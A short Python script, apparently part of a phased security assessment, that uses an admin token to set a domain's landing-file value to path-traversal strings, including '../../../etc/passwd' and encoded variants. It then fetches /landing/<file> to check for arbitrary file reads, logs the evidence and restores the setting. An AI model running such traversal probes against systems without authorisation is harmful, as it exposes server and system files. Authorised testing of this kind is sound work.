#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase16a: admin landing-file setting -> /landing/<file> read/traversal test; restores afterwards."""
import json, os, sys, time, urllib.parse
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
out = []
def call(tag, method, path, body=None, token=T, timeout=30, gap=0.8):
    r = send(method, path, token=token, json_body=body, proxy=P, timeout=timeout)
    j = jbody(r, 600)
    rec = {"tag": tag, "method": method, "path": path, "status": r.get("status"), "ms": r.get("ms"), "body": j}
    out.append(rec)
    print(tag, r.get("status"), json.dumps(j, ensure_ascii=False)[:300], flush=True)
    if gap: time.sleep(gap)
    return r, j

def raw_get(tag, path):
    r = send("GET", path, proxy=P, timeout=25)
    b = r.get("body") or b""
    hd = {k: v for k, v in (r.get("headers") or {}).items() if k.lower() in ("content-type", "content-length", "content-disposition")}
    rec = {"tag": tag, "path": path, "status": r.get("status"), "headers": hd, "len": len(b), "preview": b[:300].decode("utf-8", "replace")}
    out.append(rec)
    print(tag, r.get("status"), hd, len(b), rec["preview"][:160].replace("\n", " "), flush=True)
    time.sleep(0.8)

_, d0 = call("domains_before", "GET", "/api/admin/domains")
print("domains:", [(x.get("id"), x.get("domain"), x.get("landingFile")) for x in (d0 or {}).get("data") or []], flush=True)

vals = [
    ("plain", "q7k2probe.html"),
    ("up1", "../package.json"),
    ("up2", "../../package.json"),
    ("up3", "../../../etc/passwd"),
    ("enc", "..%2fpackage.json"),
    ("enc2", "..%252fpackage.json"),
]
for name, v in vals:
    call("land_set_" + name, "PUT", "/api/admin/domains/3/landing-file", {"landingFile": v}, gap=0.6)
    raw_get("land_get_raw_" + name, "/landing/" + v)
    raw_get("land_get_enc_" + name, "/landing/" + urllib.parse.quote(v, safe=""))

call("land_restore", "PUT", "/api/admin/domains/3/landing-file", {"landingFile": ""}, gap=0.6)
_, d1 = call("domains_after", "GET", "/api/admin/domains")
print("domains after:", [(x.get("id"), x.get("domain"), x.get("landingFile")) for x in (d1 or {}).get("data") or []], flush=True)

json.dump(out, open(os.path.join(HERE, "evidence", "p16_landing_file.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved")
